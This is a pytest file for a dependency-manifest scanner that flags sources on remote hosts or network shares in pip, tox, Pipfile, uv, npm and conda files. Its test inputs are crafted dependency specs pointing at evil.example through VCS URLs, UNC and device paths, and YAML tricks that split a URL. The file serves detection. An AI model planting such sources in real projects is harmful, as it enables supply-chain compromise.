"""Sources pip, tox, pipenv, uv and npm take that were named nowhere: an editable written `name @ location` on a share,
the bare VCS schemes pip clones from, a VCS scheme with a `-` in it, every tox configuration's `deps`, a device path to
a share, and a share as a Pipfile, uv or npm path. Each test asserts both halves."""
from __future__ import annotations

from pathlib import Path

import pytest

from entrovouch import manifests


def _rows(line: str) -> list[str]:
    return [d for _, d in manifests._requirement_remotes(line)]


@pytest.mark.parametrize("line", ["-e x@'file:////evil.example/share/proj'", "--editable=x@'file:////evil.example/share/proj'",
                                  "--pre -e x@'file:////evil.example/share/proj'",
                                  '-e x@"file://localhost//evil.example/share/proj"'])
def test_an_editable_written_name_at_location_on_a_share_is_a_source(line):
    assert any("network share" in d for d in _rows(line)), line


@pytest.mark.parametrize("line", ["-e git://evil.example/repo.git#egg=x", "-e GIT://evil.example/repo.git#egg=x",
                                  "--editable svn://evil.example/repo#egg=x",
                                  "hg+static-http://evil.example/repo", "-e hg+static-http://evil.example/repo#egg=x",
                                  "x @ hg+static-http://evil.example/repo"])
def test_every_vcs_scheme_pip_clones_from_is_a_source(line):
    assert any("evil.example" in d for d in _rows(line)), line


@pytest.mark.parametrize("line", ["requests>=2", "-e .", "./lib", "x @ file:///opt/x.whl"])
def test_an_ordinary_or_local_line_stays_unreported(line):
    assert _rows(line) == [], line


def _tree(tmp_path: Path, files: dict) -> list:
    for rel, body in files.items():
        (tmp_path / rel).write_text(body, encoding="utf-8")
    return [(r.file, r.kind, r.detail) for r in manifests.collect_manifests(tmp_path).remotes]


@pytest.mark.parametrize("files", [
    {"tox.ini": "[testenv]\ndeps =\n    pytest\n    git+ssh://git@evil.example/o/r.git\n"},
    {"tox.ini": "[testenv:docs]\ndeps = -e git://evil.example/repo.git#egg=x\n"},
    {"tox.ini": "[testenv]\ndeps =\n    --find-links //evil.example/share/wheels\n    x\n"},
    {"setup.cfg": "[metadata]\nname = p\n[testenv]\ndeps = https://evil.example/x-1.0.whl\n"},
    {"pyproject.toml": "[tool.tox]\nlegacy_tox_ini = '''\n[testenv]\ndeps = https://evil.example/x-1.0.whl\n'''\n"},
    {"pyproject.toml": "[tool.tox.env_run_base]\ndeps = ['https://evil.example/x-1.0.whl']\n"},
    {"tox.toml": "[env_run_base]\ndeps = ['https://evil.example/x-1.0.whl']\n[env.docs]\ndeps = ['git+https://evil.example/r']\n"},
])
def test_every_tox_configuration_s_deps_are_read_for_their_sources(files, tmp_path):
    rows = _tree(tmp_path, files)
    assert any("evil.example" in d for _, _, d in rows), files


def test_ordinary_tox_deps_stay_unreported(tmp_path):
    rows = _tree(tmp_path, {"tox.ini": "[testenv]\ndeps =\n    pytest>=8\n    py312: coverage\n    -r requirements-dev.txt\n",
                            "tox.toml": "[env_run_base]\ndeps = ['pytest>=8']\n"})
    assert rows == []


@pytest.mark.parametrize("loc", [r"\\?\GLOBALROOT\Device\Mup\evil.example\share\x.whl",
                                 r"\\.\GLOBALROOT\Device\Mup\evil.example\share\x.whl",
                                 "//?/GLOBALROOT/Device/Mup/evil.example/share/x.whl"])
def test_a_device_path_to_a_share_is_a_share(loc):
    assert any("network share" in d for d in _rows(loc)), loc
    _, remotes, _, _ = manifests._read_environment_yml(f"channels:\n  - {loc}\n", "environment.yml")
    assert any("network share" in r.detail for r in remotes), loc


@pytest.mark.parametrize("loc", ["file:////./C:/x.whl", "file:////?/C:/x.whl", "file://localhost//./C:/x.whl",
                                 r"\\?\C:\wheels\x.whl"])
def test_a_device_path_to_a_drive_of_this_machine_is_no_share(loc):
    assert manifests._share_location(loc) is False, loc


@pytest.mark.parametrize("files, needle", [
    ({"Pipfile": '[packages]\nx = {path = "\\\\\\\\evil.example\\\\share\\\\x"}\n'}, "evil.example"),
    ({"Pipfile": '[packages]\nx = {file = "//evil.example/share/x.whl"}\n'}, "evil.example"),
    ({"pyproject.toml": '[project]\nname = "p"\ndependencies = ["x"]\n[tool.uv.sources]\nx = {path = "//evil.example/share/x"}\n'},
     "evil.example"),
    # (npm opens a share only for `file:////host/...` and `file:////?/UNC/host/...`, as npm-package-arg resolves them;
    # `file:\\\\host` and a bare `//host` resolve to the drive of this machine)
    ({"package.json": '{"dependencies": {"x": "file:////evil.example/share/x"}}'}, "evil.example"),
    ({"package.json": '{"dependencies": {"x": "file:////?/UNC/evil.example/share/x"}}'}, "evil.example"),
])
def test_a_share_given_as_a_path_elsewhere_is_a_source(files, needle, tmp_path):
    assert any(needle in d for _, _, d in _tree(tmp_path, files)), files


def test_a_local_path_elsewhere_stays_unreported(tmp_path):
    rows = _tree(tmp_path, {"Pipfile": '[packages]\nx = {path = "../lib"}\ny = {path = "file:///C:/x"}\n',
                            "package.json": '{"dependencies": {"x": "file:../lib", "y": "//evil.example/share/x"}}'})
    assert not any("network share" in d or "../lib" in d or "file:///C:" in d or "evil.example" in d for _, _, d in rows)


def test_an_attached_editable_path_is_still_a_requirement_that_names_no_package():
    paths = manifests._path_requirements("-e/opt/src/proj\n-e'../lib'\n", "requirements.txt")
    assert len(paths) == 2


@pytest.mark.parametrize("text", [
    "dependencies:\n  - pip: &a [pkg @ https:/\\, /evil.example/p.whl]\n",
    "dependencies:\n  - pip: !!seq [pkg @ https:/\\, /evil.example/p.whl]\n",
    "dependencies:\n  - ? pip\n    : [pkg @ https:/\\, /evil.example/p.whl]\n",
    "dependencies:\n  - pip:\n    -\n      pkg @ https:/\\\n    - /evil.example/p.whl\n",
])
def test_pip_joins_after_an_anchor_a_tag_a_complex_key_or_a_dash_alone(text):
    _, remotes, errors, _ = manifests._read_environment_yml(text, "environment.yml")
    assert errors and any("evil.example" in r.detail for r in remotes), text
